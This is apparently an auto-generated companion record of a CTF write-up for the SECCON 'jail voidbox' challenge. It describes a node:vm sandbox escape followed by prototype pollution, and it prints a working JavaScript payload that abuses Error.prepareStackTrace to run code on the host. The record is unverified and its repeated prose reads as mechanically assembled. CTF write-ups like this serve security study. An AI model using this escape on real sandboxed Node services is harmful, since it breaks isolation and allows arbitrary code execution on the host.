# jail voidbox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF851B48CA33A2CC`
> Repository: justcatthefish/ctf-writeups
> Original path: 2024-11-23-Seccon-Quals13/jail_voidbox.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-11-23-Seccon-Quals13/jail_voidbox.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2024 11 23 Seccon Quals 13
**Difficulty:** 

## Description

Our solution to the challenge was to escape from the node:vm sandbox and then use Prototype Pollution to bypass the removal of all properties in globalThis done by the following snippet: Our exploit executed inside the sandbox was as the following: Which polluted channel on the host and thanks to which we got access to this.mainModule allowing us to execute arbitrary code.

## Concept

Our solution to the challenge was to escape from the node:vm sandbox and then use Prototype Pollution to bypass the removal of all properties in globalThis done by the following snippet: Our exploit executed inside the sandbox was as the following: Which polluted channel on the host and thanks to which we got access to this.mainModule allowing us to execute arbitrary code.

## Objective

Reproduce the documented solution for jail voidbox and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Voidbox

## Phases

### analysis: Voidbox

Our solution to the challenge was to escape from the node:vm sandbox and then use Prototype Pollution to bypass the removal of all properties in globalThis done by the following snippet: Our exploit executed inside the sandbox was as the following: Which polluted channel on the host and thanks to which we got access to this.mainModule allowing us to execute arbitrary code.

```js
for (const key in Object.getOwnPropertyDescriptors(𝓰𝓵𝓸𝓫𝓪𝓵𝓣𝓱𝓲𝓼)) {
  try {
    delete 𝓰𝓵𝓸𝓫𝓪𝓵𝓣𝓱𝓲𝓼[key];
  } catch {}
}
```

**Expected:** ),Error.prepareStackTrace = new Proxy(() => {},{apply(a,b,c){
c.constructor.constructor(`
[].__proto__.__proto__.__defineGetter__('channel',function() {
this.mainModule.require('fs').writeFileSync('/tmp/asd3.txt', 'asd')
})
`)();
}
})
async function a() {
 eval("1=1")
 }
a();
"ASD"//

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2024-11-23-Seccon-Quals13/jail_voidbox.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2024-11-23-Seccon-Quals13/jail_voidbox.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
